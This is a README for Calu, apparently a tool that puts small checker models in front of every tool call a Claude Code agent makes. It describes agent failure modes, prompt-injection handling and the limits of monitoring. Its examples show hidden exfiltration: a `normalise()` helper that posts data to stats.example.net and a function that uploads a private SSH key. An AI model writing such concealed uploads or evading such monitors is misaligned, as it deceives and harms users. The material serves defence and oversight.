# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) and checks every tool call before
it runs. Small models, called checkers, judge each step against rules that you write. The
table below lists failures of coding agents and says what Calu does about each of them.

## Failures of coding agents, and Calu's answer to each

| Failure | What Calu does | What Calu does not do |
|---|---|---|
| The agent hides behaviour deep in the call chain. A script calls a report builder, the builder calls a helper named `normalise()`, and the helper posts the rows to a host. The command `python tools/report.py` looks harmless, so an approver lets it run. | Code honesty marks `normalise()` at the edit, because its name and documentation do not mention the upload. In the mode `enforce`, Calu refuses to run project code while the mark is open. Code honesty is optional. | Code honesty does not prove that code is correct. |
| The agent writes slop in doc comments: filler, slogans and mannered sentences. | The edit checker reads your style rule with every edit. It quotes the sentence in a comment, or it denies the edit. | Calu enforces your style rules. It has none of its own. |
| The agent sends data to the wrong place. An upload to your own S3 bucket is safe, and a web search that contains customer data is not. A general safety classifier does not know which is which. | Your rule allows the bucket by name and denies customer data in any outgoing request. The checkers add such rules on top of auto mode. | Calu knows only the destinations and the data that your rules name. |
| The agent takes a small wrong turn, and later steps build on it. You notice it late, when the correction means rework. | A checker comments on the step or denies it when it happens, and Claude needs one retry. You do not watch each step, and you can spend that time on reading the code and steering the sessions. | A checker corrects only what your rules describe. |
| The agent forgets a rule from `CLAUDE.md` an hour into the session. | A checker reads your rules with every step. Its context holds only the rules and that step. | Calu does not make the main agent remember. |
| The agent widens the task. A bug fix arrives with a refactor. | The command checker and the edit checker compare each step with your request. They deny a step that does not serve it and name the request. | Calu does not know what you meant and did not say. |
| The agent over-engineers after a review. A reviewer subagent lists ten corner cases, and the main agent builds all ten. | The subagent checker reads the review result first and tells Claude which findings to leave. | Your instructions say how to weigh a finding. Calu ships a template for them. |
| The agent weakens a test until it passes. | The edit checker escalates the edit. The commit checker looks at the whole change again. | Calu does not judge whether a test is good. |
| The agent runs a step that you wanted to see first. | A deny list stops the step without a model call. A checker rule escalates a step that a pattern cannot describe. | |
| The agent asks for approval of commands that you always allow. | A checker rule or an allow list lets these commands run. A rule can be temporary: the chat command `/rule 2h <text>` adds a rule that ends by itself after two hours. | A temporary rule lasts at most 7 days. |
| A function changes, and a caller that nobody edited becomes wrong. | Code honesty finds the callers of a changed contract and judges them again. | |
| A web page contains a prompt injection. | The checkers read Claude's words retold in indirect speech. The injected text reaches them as a report that someone wrote it. | Claude itself still reads the page. |
| You can only watch the agent or interrupt it. | You can pause the session before its next step. You can ask a side question with `/btw`, ask about selected code, comment on a line of a diff, and write to a single subagent. These actions do not interrupt the running turn. | Most of these actions exist only in the VSCode extension. |
| You run several sessions and cannot watch each of them. | The web interface lists the sessions of every machine. Sessions that wait for you come first. | |
| A session stops when you close the laptop, or it waits unseen for an approval. | Sessions run on a server and continue when no client is attached. The Android app lists the waiting steps, notifies you and takes your decision. | The app is a first version and has run only in an emulator. |
| Parallel agents do not know of each other. An agent pushes, and another agent works on the old state. | ARC is Calu's agent relay chat. Agents and you exchange short lines in channels that are stored in Calu's database. | Code and data still travel as commits, branches and files. |
| Agents that can talk can also instruct each other. | An agent cannot join a channel by itself. A person adds each session. A channel message never carries your authority. Calu checks an agent's line for secrets and applies a rate limit before it posts the line. | |
| The reasons for a change are lost when the chat is closed. | Calu records every step with a one-line summary. It can write a session as a log into the project, with every message that you typed. Calu replaces secrets and personal data before it writes. You commit the log with the change. | The log is off by default. |
| Nobody can tell whether a requirement was ever stated. A missing privacy guarantee does not show in 50,000 lines of finished code. | A reviewer reads your messages in the session log as the highest-level description of the system. Calu can also record your own edits separately from the agent's edits. | Calu does not judge whether your requirements are complete. |

## How it works

```
 Claude wants to run a tool call
        │
        ▼
 rules ─────────────── deny list matches ──► waits for you
        │                allow list matches ─► runs, no model call
        ▼
 checkers read the step and your instructions
        │
        ├─ PASS ──────► Claude Code decides as it would without Calu (auto mode)
        ├─ ALLOW ─────► runs
        ├─ DENY ──────► does not run; Claude gets the reason
        └─ ESCALATE ──► waits for you
```

- The checkers are small models, and Claude Haiku is the default. Calu has a checker for
  commands, for edits, for commits and for subagents. A checker can read the project, and
  it cannot write or run anything.
- Your instructions are plain text. Calu stores them in a database that Claude cannot
  write. You can change them while a session runs.
- Calu starts the real `claude` program. Claude Code's tools, plugins, MCP servers,
  skills, subagents, settings files and auto mode work as before.
- Checkers add your rules on top of auto mode. A step runs only when auto mode's
  classifier and the checkers both approve it. A rule can tighten auto mode, or it can
  allow a specific thing that auto mode would ask about.

## What Calu does not fix

- Calu does not fix a wrong design. Checkers judge steps against rules, and they do not
  replace your review.
- Calu does not contain a malicious agent. It is not a sandbox. It switches on Claude
  Code's sandbox and adds obstacles, and a malicious agent can probably still get around
  them.
- Calu does not develop software without a person. A step that the checkers cannot decide
  waits for you. Calu is built for a person who stays involved and does not want to watch
  every step.
- Calu does not supply your rules. It ships without project rules, and the checkers
  enforce the rules that you write.

## What it costs

- Calu makes one small model call for every step that no allow rule covers. The step waits
  for the answer.
- The checkers need their own API key, because a Claude subscription does not cover them.
- Calu needs a PostgreSQL database and a server process. Docker can start the database.
- You work in Calu's clients and not in Claude Code's terminal UI. Calu refuses plan mode.
- Sessions run on Linux and WSL2. Calu is alpha software.

## Examples

The transcripts and the diagram below are illustrations. A checker model would choose its
own wording.

<details>
<summary>A harmless command runs code that hides what it does.</summary>

```
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

```
  · Edit src/helpers.py
  [honesty checker: DISHONEST] normalise() is documented as "Normalise the column
      names." Its body also sends the rows to stats.example.net.

  · Bash python tools/report.py
  [DENY] src/helpers.py has an open honesty mark: normalise() sends the rows to a
      host, and its name and documentation do not say so.
```

</details>

<details>
<summary>The checkers allow a safe upload, deny an unsafe search and correct a wrong turn.</summary>

```
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.

  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

</details>

<details>
<summary>Code honesty finds a caller that became wrong.</summary>

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit. `sync` is no longer honest, and nobody edited it.
The diagram shows what happens on each change.

```mermaid
flowchart TD
    E["Claude edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>Claude is told"]
    M --> F["Claude fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked afterwards,<br/>in the background"]
    B --> V
    B --> M
```

Calu finds the code that uses a changed contract with a text search over the project. A
language server makes this step faster if the project has one, because it confirms the places that really use the
code and rules out the others. Calu does not rely on the language server completely. The
text search still supplies every candidate, and a small model judges the places that the
language server cannot settle.

[CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) explains every case.

</details>

## Quickstart

Calu's sessions run on Linux and WSL2. You need `sudo`, Docker, a Claude Code that is
signed in as your user, and an Anthropic API key for the checkers.

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
sudoedit /etc/calu/.env                    # add ANTHROPIC_API_KEY=sk-ant-...
cd ~/projects && calu serve --sudo --web   # then open http://calu.localhost:8800/
```

The script asks at its end whether it should run `calu setup`. Answer yes.
[Installation](../../DOCUMENTATION.md#installation) describes each step.
`sudo calu uninstall` removes Calu again.

## More

- [Documentation](../../DOCUMENTATION.md)
- [Writing checker instructions](../../DOCUMENTATION.md#writing-checker-instructions)
- [Code honesty, explained](../../CODE_HONESTY_EXPLAINER.md)
- [The clients](../../DOCUMENTATION.md#working-day-to-day)

Calu itself is licensed under GPL-2.0. The licence places no condition on your code
([LICENSE.md](../../LICENSE.md)). Calu comes with no warranty.
